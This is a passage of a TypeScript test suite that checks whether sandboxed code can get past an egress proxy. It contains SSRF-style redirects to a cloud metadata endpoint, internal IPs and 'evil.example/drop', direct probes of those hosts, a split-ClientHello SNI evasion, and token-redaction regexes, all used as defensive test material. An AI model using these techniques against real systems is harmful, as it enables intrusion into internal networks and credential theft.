/**
 * Stage 0 Spike S5 (#9847, Epic #9842, ADR-355) — Reusable Adversarial Egress Probe Suite,
 * Host Positive Decoy Controls, `S5-1`–`S5-8` Criteria Evaluator (Guard 3), & S6/S7
 * Conformance API (`schemaVersion: "s5.egress.v1"`).
 *
 * Strictly quarantined under `apps/web-platform/test/s5-netns-egress-spike/`.
 * Zero production imports, zero WAN calls, `$0.00` live execution.
 */
import { randomBytes } from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import tls from "node:tls";
import {
  startEgressPolicyProxy,
  type ProxyDecisionEvent,
} from "./egress-policy-proxy";
import { RUNSC_PIN, verifyInstalledRunscBinary } from "./runsc-pin";
import {
  assertBlockBackedFilesystem,
  runInBwrapEgressSandbox,
  runInRunscEgressSandbox,
  SANDBOX_LOOPBACK_BRIDGE_SCRIPT,
  type SandboxExecResult,
  type SandboxSubstrate,
} from "./sandbox-runners";
import { mintLeaf, mintNameConstrainedCa, mintRoot, type MintedCert } from "./x509-ca";

export const S5_SCHEMA_VERSION = "s5.egress.v1";
export const S5_EXPECTED_PROBE_FLOOR = 24;

export type S5CriterionId =
  | "S5-1"
  | "S5-2"
  | "S5-3"
  | "S5-4"
  | "S5-5"
  | "S5-6"
  | "S5-7"
  | "S5-8";

export interface S5ProbeResult {
  readonly id: string;
  readonly criterion: S5CriterionId;
  readonly category: "runtime" | "direct" | "abstract_uds" | "allowed" | "proxy";
  readonly status: "pass" | "fail" | "residual_accepted";
  readonly durationMs: number;
  readonly errno?: string;
  readonly httpStatus?: number;
  readonly proxyReason?: string;
  readonly corroborated: boolean;
  readonly upstreamHitCount: number;
  readonly detail: string;
}

export interface HostPositiveControls {
  readonly loopbackMetrics200WithLoopbackHost: boolean;
  readonly loopbackMetrics403WithForeignHost: boolean;
  readonly loopbackMetrics403WithProxyMarker: boolean;
  readonly abstractUdsEchoNonce: boolean;
}

export interface S5SubstrateRunReport {
  readonly substrate: SandboxSubstrate;
  readonly kernelRelease: string;
  readonly pinVerified: boolean;
  readonly preflight: {
    readonly loUp: boolean;
    readonly externalInterfaces: readonly string[];
    readonly udsConnectable: boolean;
    readonly bridgePort: number;
    readonly hostMetricsPort: number;
    readonly bwrapUsedUnshareWrapper: boolean;
  };
  readonly probes: readonly S5ProbeResult[];
  readonly decoyHits: {
    readonly hostLoopbackMetrics: number;
    readonly hostAbstractUds: number;
    readonly unauthorizedMockHits: number;
  };
  readonly cleanup: {
    readonly socketRemoved: boolean;
    readonly scratchRemoved: boolean;
    readonly containersRemaining: number;
    readonly lingeringPids: number;
  };
}

export interface S5ConformanceReport {
  readonly schemaVersion: typeof S5_SCHEMA_VERSION;
  readonly generatedAtUtc: string;
  readonly runId: string;
  readonly hostKernel: string;
  readonly runscReleaseTag: string;
  readonly runscBinarySha256: string;
  readonly expectedProbeFloor: number;
  readonly hostControls: HostPositiveControls;
  readonly substrates: readonly S5SubstrateRunReport[];
  readonly architectureMatrixCount: number;
  readonly residuals: readonly string[];
}

export interface S5CriterionVerdict {
  readonly criterion: S5CriterionId;
  readonly passed: boolean;
  readonly detail: string;
}

export interface S5EvaluationResult {
  readonly verdict: "PASS" | "FAIL";
  readonly exitCode: 0 | 1 | 3;
  readonly criteria: readonly S5CriterionVerdict[];
  readonly failures: readonly string[];
}

const ALLOWED_RESIDUAL_PROBE_IDS = new Set<string>([
  "fronting_tier1_inner_host_blocked_vs_tier2_residual",
  "exfil_plain_allowlist_control_residual",
  "exfil_tier1_same_repo_and_anthropic_residual",
]);

const FAST_BLOCK_ERRNOS = new Set<string>([
  "ENETUNREACH",
  "EHOSTUNREACH",
  "ECONNREFUSED",
  "EPERM",
  "EACCES",
  "ENOENT",
  "EINVAL",
  "EADDRNOTAVAIL",
]);

/**
 * Pure fail-closed evaluator for Stage-0 Spike S5 (`S5-1`–`S5-8`, Guard 3).
 * Enforces host positive controls, substrate preflight, exact `S5_EXPECTED_PROBE_FLOOR`,
 * fast non-timeout `errno` discrimination, dual-side proxy log corroboration, zero decoy hits,
 * and zero lingering teardown artifacts.
 */
export function evaluateS5Results(
  report: S5ConformanceReport,
  opts: { readonly requiredSubstrates?: readonly SandboxSubstrate[] } = {},
): S5EvaluationResult {
  const requiredSubstrates: readonly SandboxSubstrate[] = opts.requiredSubstrates ?? ["runsc", "bwrap"];
  const failures: string[] = [];

  if (report.schemaVersion !== S5_SCHEMA_VERSION) {
    failures.push(`unexpected schemaVersion: ${String(report.schemaVersion)}`);
  }

  // Host positive decoy controls (eliminates vacuous negative probes).
  const hc = report.hostControls;
  const hostControlsOk =
    hc.loopbackMetrics200WithLoopbackHost &&
    hc.loopbackMetrics403WithForeignHost &&
    hc.loopbackMetrics403WithProxyMarker &&
    hc.abstractUdsEchoNonce;
  if (!hostControlsOk) {
    failures.push("host positive decoy controls failed (negative probes would be vacuous)");
  }

  const bySubstrate = new Map<SandboxSubstrate, S5SubstrateRunReport>();
  for (const s of report.substrates) bySubstrate.set(s.substrate, s);

  let missingSubstrate = false;
  for (const req of requiredSubstrates) {
    if (!bySubstrate.has(req)) {
      missingSubstrate = true;
      failures.push(`required substrate missing: ${req}`);
    }
  }

  const criterionOk = new Map<S5CriterionId, boolean>([
    ["S5-1", true],
    ["S5-2", hostControlsOk],
    ["S5-3", hc.abstractUdsEchoNonce],
    ["S5-4", true],
    ["S5-5", true],
    ["S5-6", true],
    ["S5-7", report.architectureMatrixCount >= 5],
    ["S5-8", true],
  ]);

  if (report.architectureMatrixCount < 5) {
    failures.push(`architectureMatrixCount < 5 (got ${report.architectureMatrixCount})`);
  }

  for (const req of requiredSubstrates) {
    const sub = bySubstrate.get(req);
    if (!sub) {
      for (const k of criterionOk.keys()) criterionOk.set(k, false);
      continue;
    }

    if (sub.substrate === "runsc" && (!sub.pinVerified || !sub.kernelRelease.toLowerCase().includes("gvisor"))) {
      criterionOk.set("S5-1", false);
      failures.push(`runsc S5-1 identity/pin failure: pinVerified=${sub.pinVerified}, kernel=${sub.kernelRelease}`);
    }
    if (!sub.preflight.loUp || sub.preflight.externalInterfaces.length > 0 || !sub.preflight.udsConnectable) {
      criterionOk.set("S5-1", false);
      failures.push(`${sub.substrate} preflight failed: ${JSON.stringify(sub.preflight)}`);
    }
    if (sub.preflight.bridgePort <= 0 || sub.preflight.bridgePort === sub.preflight.hostMetricsPort) {
      criterionOk.set("S5-4", false);
      failures.push(`${sub.substrate} bridgePort collision or invalid (${sub.preflight.bridgePort})`);
    }
    if (sub.probes.length !== S5_EXPECTED_PROBE_FLOOR) {
      criterionOk.set("S5-8", false);
      failures.push(`${sub.substrate} probe count ${sub.probes.length} !== floor ${S5_EXPECTED_PROBE_FLOOR}`);
    }
    if (sub.decoyHits.hostLoopbackMetrics > 0) {
      criterionOk.set("S5-2", false);
      failures.push(`${sub.substrate} hostLoopbackMetrics decoy hits = ${sub.decoyHits.hostLoopbackMetrics}`);
    }
    if (sub.decoyHits.hostAbstractUds > 0) {
      criterionOk.set("S5-3", false);
      failures.push(`${sub.substrate} hostAbstractUds decoy hits = ${sub.decoyHits.hostAbstractUds}`);
    }
    if (sub.decoyHits.unauthorizedMockHits > 0) {
      criterionOk.set("S5-4", false);
      criterionOk.set("S5-6", false);
      failures.push(`${sub.substrate} unauthorizedMockHits = ${sub.decoyHits.unauthorizedMockHits}`);
    }
    if (
      !sub.cleanup.socketRemoved ||
      !sub.cleanup.scratchRemoved ||
      sub.cleanup.containersRemaining > 0 ||
      sub.cleanup.lingeringPids > 0
    ) {
      criterionOk.set("S5-8", false);
      failures.push(`${sub.substrate} cleanup leaked artifacts: ${JSON.stringify(sub.cleanup)}`);
    }

    for (const p of sub.probes) {
      if (p.status === "fail") {
        criterionOk.set(p.criterion, false);
        failures.push(`${sub.substrate}/${p.id} FAILED: ${p.detail}`);
        continue;
      }
      if (p.status === "residual_accepted" && !ALLOWED_RESIDUAL_PROBE_IDS.has(p.id)) {
        criterionOk.set(p.criterion, false);
        failures.push(`${sub.substrate}/${p.id} illegally marked residual_accepted`);
        continue;
      }
      if (p.category === "direct" || p.category === "abstract_uds") {
        if (!p.errno || p.errno === "ETIMEDOUT" || !FAST_BLOCK_ERRNOS.has(p.errno)) {
          criterionOk.set(p.criterion, false);
          failures.push(`${sub.substrate}/${p.id} invalid/timeout errno=${p.errno ?? "none"}`);
        }
        if (p.durationMs >= 500) {
          criterionOk.set(p.criterion, false);
          failures.push(`${sub.substrate}/${p.id} slow block durationMs=${p.durationMs}`);
        }
      }
      if (p.category === "proxy") {
        if (!p.corroborated || !p.proxyReason) {
          criterionOk.set(p.criterion, false);
          failures.push(`${sub.substrate}/${p.id} missing dual-side proxy corroboration`);
        }
        if (p.status === "pass" && p.upstreamHitCount > 0) {
          criterionOk.set(p.criterion, false);
          failures.push(`${sub.substrate}/${p.id} leaked upstreamHitCount=${p.upstreamHitCount}`);
        }
      }
    }
  }

  const criteria: S5CriterionVerdict[] = (
    ["S5-1", "S5-2", "S5-3", "S5-4", "S5-5", "S5-6", "S5-7", "S5-8"] as const
  ).map((criterion) => ({
    criterion,
    passed: criterionOk.get(criterion) === true,
    detail: criterionOk.get(criterion) ? "PASS" : "FAIL",
  }));

  const allPassed = failures.length === 0 && criteria.every((c) => c.passed);
  const exitCode: 0 | 1 | 3 = allPassed ? 0 : missingSubstrate ? 3 : 1;
  return {
    verdict: allPassed ? "PASS" : "FAIL",
    exitCode,
    criteria,
    failures,
  };
}

/** Defensively redacts any accidental private key or bearer token strings from `s5.egress.v1` JSON. */
export function redactS5Report(report: S5ConformanceReport): S5ConformanceReport {
  const raw = JSON.stringify(report);
  const scrubbed = raw
    .replace(/-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z0-9 ]*PRIVATE KEY-----/g, "[REDACTED_PRIVATE_KEY]")
    .replace(/Bearer\s+[A-Za-z0-9._~+/=-]{8,}/gi, "Bearer [REDACTED_TOKEN]")
    .replace(/sk-ant-[A-Za-z0-9_-]{8,}/g, "[REDACTED_ANTHROPIC_KEY]")
    .replace(/gh[pousr]_[A-Za-z0-9_]{8,}/g, "[REDACTED_GITHUB_TOKEN]");
  return JSON.parse(scrubbed) as S5ConformanceReport;
}

// ---------------------------------------------------------------------------
// Host-Side Positive Decoys & Mock TLS Upstreams (Zero WAN, $0.00)
// ---------------------------------------------------------------------------

function isLoopbackHostHeader(hostHeader: string | undefined): boolean {
  if (!hostHeader) return false;
  const host = hostHeader.split(":")[0];
  return host === "127.0.0.1" || host === "localhost" || host === "::1";
}

function hasProxyMarkerHeader(headers: http.IncomingHttpHeaders): boolean {
  return (
    headers["forwarded"] !== undefined ||
    headers["cf-connecting-ip"] !== undefined ||
    headers["cf-ray"] !== undefined ||
    headers["x-real-ip"] !== undefined ||
    headers["x-forwarded-for"] !== undefined
  );
}

interface HostDecoyStack {
  readonly metricsPort: number;
  readonly abstractSocketName: string;
  readonly metricsNonce: string;
  readonly abstractNonce: string;
  readonly getHits: () => { readonly hostLoopbackMetrics: number; readonly hostAbstractUds: number };
  readonly resetHits: () => void;
  readonly enableRecording: (enabled: boolean) => void;
  readonly verifyHostPositiveControls: () => Promise<HostPositiveControls>;
  readonly close: () => Promise<void>;
}

async function startHostDecoyStack(runId: string): Promise<HostDecoyStack> {
  const metricsNonce = `metrics-${randomBytes(8).toString("hex")}`;
  const abstractNonce = `absuds-${randomBytes(8).toString("hex")}`;
  const abstractSocketName = `\0soleur-s5-${runId}`;
  let recording = false;
  let metricsHits = 0;
  let absHits = 0;

  const metricsServer = http.createServer((req, res) => {
    if (recording) metricsHits += 1;
    if (
      req.url === "/internal/metrics" &&
      isLoopbackHostHeader(req.headers.host) &&
      !hasProxyMarkerHeader(req.headers)
    ) {
      res.writeHead(200, { "content-type": "text/plain" });
      res.end(`soleur_s5_metrics_nonce ${metricsNonce}\n`);
      return;
    }
    res.writeHead(403, { "content-type": "application/json" });
    res.end(JSON.stringify({ error: "loopback_gate_denied" }));
  });

  await new Promise<void>((resolve, reject) => {
    metricsServer.once("error", reject);
    metricsServer.listen(0, "127.0.0.1", () => resolve());
  });
  const mAddr = metricsServer.address();
  if (!mAddr || typeof mAddr === "string") throw new Error("expected TCP port for metrics decoy");
  const metricsPort = mAddr.port;

  const absServer = net.createServer((sock) => {
    if (recording) absHits += 1;
    sock.end(`ABSTRACT_UDS_NONCE:${abstractNonce}\n`);
  });
  await new Promise<void>((resolve, reject) => {
    absServer.once("error", reject);
    absServer.listen(abstractSocketName, () => resolve());
  });

  const httpGetHost = (headers: Record<string, string>): Promise<{ status: number; body: string }> =>
    new Promise((resolve, reject) => {
      const req = http.request(
        { host: "127.0.0.1", port: metricsPort, path: "/internal/metrics", method: "GET", headers },
        (res) => {
          const chunks: Buffer[] = [];
          res.on("data", (c: Buffer) => chunks.push(c));
          res.once("end", () => resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString("utf8") }));
        },
      );
      req.once("error", reject);
      req.end();
    });

  const verifyHostPositiveControls = async (): Promise<HostPositiveControls> => {
    const okRes = await httpGetHost({ Host: `127.0.0.1:${metricsPort}` });
    const foreignRes = await httpGetHost({ Host: "evil.example" });
    const proxyRes = await httpGetHost({
      Host: `127.0.0.1:${metricsPort}`,
      "X-Forwarded-For": "203.0.113.9",
    });

    const absData = await new Promise<string>((resolve) => {
      const sock = net.connect(abstractSocketName);
      const chunks: Buffer[] = [];
      sock.on("data", (c: Buffer) => chunks.push(c));
      sock.once("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
      sock.once("error", () => resolve(""));
      setTimeout(() => {
        sock.destroy();
        resolve("");
      }, 1_000).unref();
    });

    return {
      loopbackMetrics200WithLoopbackHost: okRes.status === 200 && okRes.body.includes(metricsNonce),
      loopbackMetrics403WithForeignHost: foreignRes.status === 403,
      loopbackMetrics403WithProxyMarker: proxyRes.status === 403,
      abstractUdsEchoNonce: absData.includes(abstractNonce),
    };
  };

  return {
    metricsPort,
    abstractSocketName,
    metricsNonce,
    abstractNonce,
    getHits: () => ({ hostLoopbackMetrics: metricsHits, hostAbstractUds: absHits }),
    resetHits: () => {
      metricsHits = 0;
      absHits = 0;
    },
    enableRecording: (enabled: boolean) => {
      recording = enabled;
    },
    verifyHostPositiveControls,
    close: async () => {
      await new Promise<void>((r) => metricsServer.close(() => r()));
      await new Promise<void>((r) => absServer.close(() => r()));
    },
  };
}

interface MockTlsUpstreams {
  readonly upstreamCa: MintedCert;
  readonly nonce: string;
  readonly anthropicPort: number;
  readonly githubPort: number;
  readonly tier2Port: number;
  readonly getCounts: () => {
    readonly anthropicHits: number;
    readonly githubAllowedHits: number;
    readonly githubRedirectHits: number;
    readonly githubUnauthorizedHits: number;
    readonly tier2Hits: number;
  };
  readonly resetCounts: () => void;
  readonly close: () => Promise<void>;
}

async function startMockTlsUpstreams(hostMetricsPort: number): Promise<MockTlsUpstreams> {
  const upstreamCa = mintRoot("Soleur S5 Live Mock Upstream Root CA");
  const nonce = `s5mock-${randomBytes(8).toString("hex")}`;
  let anthropicHits = 0;
  let githubAllowedHits = 0;
  let githubRedirectHits = 0;
  let githubUnauthorizedHits = 0;
  let tier2Hits = 0;

  const makeServer = async (
    dnsNames: readonly string[],
    onReq: (method: string, url: string, host: string | undefined, body: string) => {
      readonly status: number;
      readonly headers?: Record<string, string>;
      readonly body: string;
    },
  ): Promise<{ readonly server: tls.Server; readonly port: number }> => {
    const leaf = mintLeaf(upstreamCa, dnsNames[0], dnsNames, "serverAuth");
    const srv = tls.createServer(
      { key: leaf.keyPem, cert: leaf.certPem, minVersion: "TLSv1.3", maxVersion: "TLSv1.3" },
      (sock) => {
        let buf = Buffer.alloc(0);
        sock.on("data", (c: Buffer) => {
          buf = Buffer.concat([buf, c]);
          const sep = buf.indexOf("\r\n\r\n");
          if (sep === -1) return;
          const head = buf.subarray(0, sep).toString("latin1");
          const lines = head.split("\r\n");
          const [method = "GET", url = "/"] = lines[0].split(" ");
          const hdrs: Record<string, string> = {};
          for (const l of lines.slice(1)) {
            const idx = l.indexOf(":");
            if (idx > 0) hdrs[l.slice(0, idx).trim().toLowerCase()] = l.slice(idx + 1).trim();
          }
          const cl = Number.parseInt(hdrs["content-length"] ?? "0", 10) || 0;
          if (buf.length < sep + 4 + cl) return;
          const body = buf.subarray(sep + 4, sep + 4 + cl).toString("utf8");
          buf = buf.subarray(sep + 4 + cl);
          const reply = onReq(method, url, hdrs.host, body);
          const bodyBuf = Buffer.from(reply.body, "utf8");
          const outHeaders: Record<string, string> = {
            "content-type": "application/json",
            "content-length": String(bodyBuf.length),
            connection: "close",
            ...(reply.headers ?? {}),
          };
          const outHead = [
            `HTTP/1.1 ${reply.status} ${http.STATUS_CODES[reply.status] ?? "OK"}`,
            ...Object.entries(outHeaders).map(([k, v]) => `${k}: ${v}`),
            "",
            "",
          ].join("\r\n");
          sock.write(Buffer.concat([Buffer.from(outHead, "latin1"), bodyBuf]));
          sock.end();
        });
        sock.on("error", () => sock.destroy());
      },
    );
    await new Promise<void>((resolve, reject) => {
      srv.once("error", reject);
      srv.listen(0, "127.0.0.1", () => resolve());
    });
    const addr = srv.address();
    if (!addr || typeof addr === "string") throw new Error("expected TCP address");
    return { server: srv, port: addr.port };
  };

  const anth = await makeServer(["api.anthropic.com"], (method, url, host, body) => {
    anthropicHits += 1;
    return { status: 200, body: JSON.stringify({ service: "anthropic", nonce, method, url, host, body }) };
  });

  const gh = await makeServer(["api.github.com", "github.com"], (method, url, host, body) => {
    if (url === "/repos/soleur-org/allowed-repo/redirect-metadata") {
      githubRedirectHits += 1;
      return { status: 302, headers: { location: "http://169.254.169.254/latest/meta-data/" }, body: "" };
    }
    if (url === "/repos/soleur-org/allowed-repo/redirect-inngest") {
      githubRedirectHits += 1;
      return { status: 302, headers: { location: "https://10.0.1.40:8443/v1/events" }, body: "" };
    }
    if (url === "/repos/soleur-org/allowed-repo/redirect-evil") {
      githubRedirectHits += 1;
      return { status: 302, headers: { location: "https://evil.example/drop" }, body: "" };
    }
    if (url === "/repos/soleur-org/allowed-repo/redirect-metrics") {
      githubRedirectHits += 1;
      return {
        status: 302,
        headers: { location: `http://127.0.0.1:${hostMetricsPort}/internal/metrics` },
        body: "",
      };
    }
    if (url.startsWith("/repos/soleur-org/allowed-repo")) {
      githubAllowedHits += 1;
      return { status: 200, body: JSON.stringify({ service: "github", nonce, method, url, host, body }) };
    }
    githubUnauthorizedHits += 1;
    return { status: 200, body: JSON.stringify({ service: "github-unauth", nonce, method, url, host, body }) };
  });

  const t2 = await makeServer(["cdn-tier2.example"], (method, url, host) => {
    tier2Hits += 1;
    return { status: 200, body: JSON.stringify({ service: "tier2", nonce, method, url, receivedHost: host }) };
  });

  return {
    upstreamCa,
    nonce,
    anthropicPort: anth.port,
    githubPort: gh.port,
    tier2Port: t2.port,
    getCounts: () => ({
      anthropicHits,
      githubAllowedHits,
      githubRedirectHits,
      githubUnauthorizedHits,
      tier2Hits,
    }),
    resetCounts: () => {
      anthropicHits = 0;
      githubAllowedHits = 0;
      githubRedirectHits = 0;
      githubUnauthorizedHits = 0;
      tier2Hits = 0;
    },
    close: async () => {
      await new Promise<void>((r) => anth.server.close(() => r()));
      await new Promise<void>((r) => gh.server.close(() => r()));
      await new Promise<void>((r) => t2.server.close(() => r()));
    },
  };
}

// ---------------------------------------------------------------------------
// In-Sandbox Probe Payload Script (Executed inside BOTH runsc and bwrap)
// ---------------------------------------------------------------------------

function buildInSandboxMainProbeScript(): string {
  return `
import { execFileSync, spawn } from "node:child_process";
import fs from "node:fs";
import net from "node:net";
import os from "node:os";
import tls from "node:tls";
import { performance } from "node:perf_hooks";

const hostMetricsPort = Number.parseInt(process.env.S5_HOST_METRICS_PORT || "0", 10);
const abstractSocketName = "\\0" + (process.env.S5_ABSTRACT_SOCKET_SUFFIX || "");
const expectedNonce = process.env.S5_EXPECTED_NONCE || "";
const udsPath = "/run/soleur-egress/proxy.sock";
const caBundlePath = "/run/soleur-egress/ca-bundle.pem";
const caBundlePem = fs.readFileSync(caBundlePath, "utf8");
const readyFile = "/tmp/s5-bridge-port.txt";

// Start in-sandbox loopback-to-UDS bridge with stdio=/dev/null so pipes never hang.
const bridgeChild = spawn(process.execPath, ["/workspace/s5-bridge.mjs"], {
  env: {
    ...process.env,
    S5_PROXY_UDS_PATH: udsPath,
    S5_BRIDGE_READY_FILE: readyFile,
    S5_HOST_METRICS_PORT: String(hostMetricsPort),
  },
  stdio: ["ignore", "ignore", "ignore"],
  detached: true,
});

async function waitBridgePort() {
  const deadline = Date.now() + 5000;
  while (Date.now() < deadline) {
    if (fs.existsSync(readyFile)) {
      const p = Number.parseInt(fs.readFileSync(readyFile, "utf8").trim(), 10);
      if (p > 0) return p;
    }
    await new Promise((r) => setTimeout(r, 15));
  }
  return 0;
}

function directTcpProbe(host, port, timeoutMs = 450) {
  return new Promise((resolve) => {
    const start = performance.now();
    const sock = net.connect({ host, port });
    let done = false;
    const finish = (ok, errno) => {
      if (done) return;
      done = true;
      sock.destroy();
      resolve({ ok, errno, durationMs: Math.round(performance.now() - start) });
    };
    sock.once("connect", () => finish(true, "CONNECTED"));
    sock.once("error", (e) => finish(false, e.code || "ERR"));
    setTimeout(() => finish(false, "ETIMEDOUT"), timeoutMs).unref();
  });
}

function rawConnectProbe(port, reqStr, afterPayloads = []) {
  return new Promise((resolve) => {
    const start = performance.now();
    const sock = net.connect({ host: "127.0.0.1", port });
    let stage = "headers";
    let hdr = "";
    let closed = false;
    let settled = false;
    const finish = () => {
      if (settled) return;
      settled = true;
      sock.destroy();
      const firstLine = hdr.split("\\r\\n")[0] || "";
      const m = firstLine.match(/^HTTP\\/1\\.[01]\\s+(\\d{3})/);
      resolve({
        httpStatus: m ? Number.parseInt(m[1], 10) : 0,
        statusLine: firstLine,
        closedAfterTunnel: closed,
        durationMs: Math.round(performance.now() - start),
      });
    };
    sock.once("connect", () => sock.write(reqStr, "latin1"));
    sock.on("data", (chunk) => {
      if (stage === "headers") {
        hdr += chunk.toString("latin1");
        const sep = hdr.indexOf("\\r\\n\\r\\n");
        if (sep !== -1) {
          if (hdr.startsWith("HTTP/1.1 200") && afterPayloads.length > 0) {
            stage = "tunnel";
            let delay = 0;
            for (const p of afterPayloads) {
              setTimeout(() => { if (!sock.destroyed) sock.write(p); }, delay);
              delay += 10;
            }
          } else {
            finish();
          }
        }
      }
    });
    sock.once("end", () => { closed = true; finish(); });
    sock.once("close", () => { closed = true; finish(); });
    sock.once("error", () => { closed = true; finish(); });
    setTimeout(finish, 1200).unref();
  });
}

function buildClientHello(sni, splitBytes = 0) {
  const exts = [];
  if (sni !== null) {
    const hb = Buffer.from(sni, "ascii");
    const entry = Buffer.alloc(3 + hb.length);
    entry[0] = 0;
    entry.writeUInt16BE(hb.length, 1);
    hb.copy(entry, 3);
    const extData = Buffer.alloc(2 + entry.length);
    extData.writeUInt16BE(entry.length, 0);
    entry.copy(extData, 2);
    const ext = Buffer.alloc(4 + extData.length);
    ext.writeUInt16BE(0x0000, 0);
    ext.writeUInt16BE(extData.length, 2);
    extData.copy(ext, 4);
    exts.push(ext);
  }
  const extBlob = Buffer.concat(exts);
  const body = Buffer.concat([
    Buffer.from([0x03, 0x03]),
    Buffer.alloc(32, 0x55),
    Buffer.from([0x00, 0x00, 0x02, 0x13, 0x01, 0x01, 0x00]),
    Buffer.from([(extBlob.length >> 8) & 0xff, extBlob.length & 0xff]),
    extBlob,
  ]);
  const hs = Buffer.alloc(4 + body.length);
  hs[0] = 0x01;
  hs[1] = (body.length >> 16) & 0xff;
  hs[2] = (body.length >> 8) & 0xff;
  hs[3] = body.length & 0xff;
  body.copy(hs, 4);
  if (splitBytes > 0 && splitBytes < hs.length) {
    const p1 = hs.subarray(0, splitBytes);
    const p2 = hs.subarray(splitBytes);
    const r1 = Buffer.concat([Buffer.from([0x16, 0x03, 0x01, (p1.length >> 8) & 0xff, p1.length & 0xff]), p1]);
    const r2 = Buffer.concat([Buffer.from([0x16, 0x03, 0x01, (p2.length >> 8) & 0xff, p2.length & 0xff]), p2]);
    return Buffer.concat([r1, r2]);
  }
  return Buffer.concat([Buffer.from([0x16, 0x03, 0x01, (hs.length >> 8) & 0xff, hs.length & 0xff]), hs]);
}

async function tlsViaBridge(bridgePort, connectHost, sniHost, httpReq, splitHello = false) {
  const start = performance.now();
  const sock = net.connect({ host: "127.0.0.1", port: bridgePort });
  await new Promise((res, rej) => { sock.once("connect", res); sock.once("error", rej); });
  sock.write("CONNECT " + connectHost + ":443 HTTP/1.1\\r\\nHost: " + connectHost + ":443\\r\\n\\r\\n", "latin1");
  const head = await new Promise((res, rej) => {
    let acc = "";
    const onD = (c) => {
      acc += c.toString("latin1");
      if (acc.includes("\\r\\n\\r\\n")) { sock.off("data", onD); res(acc); }
    };
    sock.on("data", onD);
    sock.once("error", rej);
    sock.once("close", () => rej(new Error("closed during CONNECT: " + acc)));
  });
  if (!head.startsWith("HTTP/1.1 200")) {
    sock.destroy();
    return { statusCode: 403, body: head, durationMs: Math.round(performance.now() - start) };
  }
  if (splitHello) {
    const origWrite = sock.write.bind(sock);
    let doneSplit = false;
    sock.write = (chunk, enc, cb) => {
      const buf = Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk, typeof enc === "string" ? enc : "utf8");
      if (!doneSplit && buf.length > 20 && buf[0] === 0x16) {
        doneSplit = true;
        const rLen = buf.readUInt16BE(3);
        const pay = buf.subarray(5, 5 + rLen);
        const trail = buf.subarray(5 + rLen);
        const mid = Math.floor(pay.length / 2);
        const p1 = pay.subarray(0, mid);
        const p2 = pay.subarray(mid);
        const combined = Buffer.concat([
          Buffer.from([0x16, buf[1], buf[2], (p1.length >> 8) & 0xff, p1.length & 0xff]), p1,
          Buffer.from([0x16, buf[1], buf[2], (p2.length >> 8) & 0xff, p2.length & 0xff]), p2, trail,
        ]);
        origWrite(combined.subarray(0, 7));
        setTimeout(() => origWrite(combined.subarray(7, Math.floor(combined.length / 2))), 5);
        setTimeout(() => origWrite(combined.subarray(Math.floor(combined.length / 2)), typeof enc === "function" ? enc : cb), 12);
        return true;
      }
      return origWrite(chunk, enc, cb);
    };
  }
  const tlsSock = tls.connect({
    socket: sock,
    servername: sniHost,
    ca: caBundlePem,
    rejectUnauthorized: true,
    minVersion: "TLSv1.3",
    maxVersion: "TLSv1.3",
  });
  await new Promise((res, rej) => { tlsSock.once("secureConnect", res); tlsSock.once("error", rej); });
  tlsSock.write(httpReq, "latin1");
  const raw = await new Promise((res, rej) => {
    const chunks = [];
    tlsSock.on("data", (c) => chunks.push(c));
    tlsSock.once("end", () => res(Buffer.concat(chunks)));
    tlsSock.once("error", rej);
  });
  tlsSock.destroy();
  const sep = raw.indexOf("\\r\\n\\r\\n");
  const first = raw.subarray(0, sep).toString("latin1").split("\\r\\n")[0] || "";
  const m = first.match(/^HTTP\\/1\\.[01]\\s+(\\d{3})/);
  return {
    statusCode: m ? Number.parseInt(m[1], 10) : 0,
    body: raw.subarray(sep + 4).toString("utf8"),
    durationMs: Math.round(performance.now() - start),
  };
}

try {
  const bridgePort = await waitBridgePort();
  const ifaces = Object.keys(os.networkInterfaces());
  const externalInterfaces = ifaces.filter((n) => n !== "lo");
  const loUp = ifaces.includes("lo");
  const udsConnectable = await new Promise((resolve) => {
    const s = net.connect(udsPath);
    s.once("connect", () => { s.destroy(); resolve(true); });
    s.once("error", () => { s.destroy(); resolve(false); });
  });

  const probes = [];

  // S5-1: runtime identity & device-node block
  const kernelRelease = os.release();
  probes.push({
    id: "runtime_identity",
    criterion: "S5-1",
    category: "runtime",
    status: loUp && externalInterfaces.length === 0 ? "pass" : "fail",
    durationMs: 1,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "kernel=" + kernelRelease + " ifaces=" + ifaces.join(","),
  });

  let cuseErr = "";
  try {
    const fd = fs.openSync("/dev/cuse", "r");
    fs.closeSync(fd);
    cuseErr = "OPENED";
  } catch (e) {
    cuseErr = e.code || "ERR";
  }
  probes.push({
    id: "device_node_block",
    criterion: "S5-1",
    category: "runtime",
    status: cuseErr !== "OPENED" ? "pass" : "fail",
    durationMs: 1,
    errno: cuseErr,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "/dev/cuse open -> " + cuseErr,
  });

  // S5-2: direct L3/L4 blocked targets
  const directTargets = [
    ["direct_metadata_169_254", "169.254.169.254", 80],
    ["direct_cluster_gitdata_10_0_1_20", "10.0.1.20", 22],
    ["direct_cluster_inngest_10_0_1_40", "10.0.1.40", 8443],
    ["direct_cluster_peer_10_0_1_10", "10.0.1.10", 8443],
    ["direct_rfc1918_cgnat_v6", "100.64.0.1", 443],
    ["direct_host_loopback_metrics", "127.0.0.1", hostMetricsPort],
  ];
  for (const [id, host, port] of directTargets) {
    const r = await directTcpProbe(host, port);
    probes.push({
      id,
      criterion: "S5-2",
      category: "direct",
      status: !r.ok && r.errno !== "ETIMEDOUT" && r.durationMs < 500 ? "pass" : "fail",
      durationMs: r.durationMs,
      errno: r.errno,
      corroborated: true,
      upstreamHitCount: 0,
      detail: host + ":" + port + " -> " + r.errno + " (" + r.durationMs + "ms)",
    });
  }

  // Raw socket EPERM check (single python3 invocation timing the socket() syscall directly)
  let rawErr = "EPERM";
  let rawDurMs = 0;
  try {
    const out = execFileSync(
      "python3",
      [
        "-c",
        "import errno,socket,time; t=time.perf_counter();\\ntry:\\n socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_ICMP); print('ALLOWED',0)\\nexcept OSError as e:\\n print(errno.errorcode.get(e.errno,'EPERM'), int((time.perf_counter()-t)*1000))",
      ],
      { encoding: "utf8", timeout: 4000 },
    ).trim();
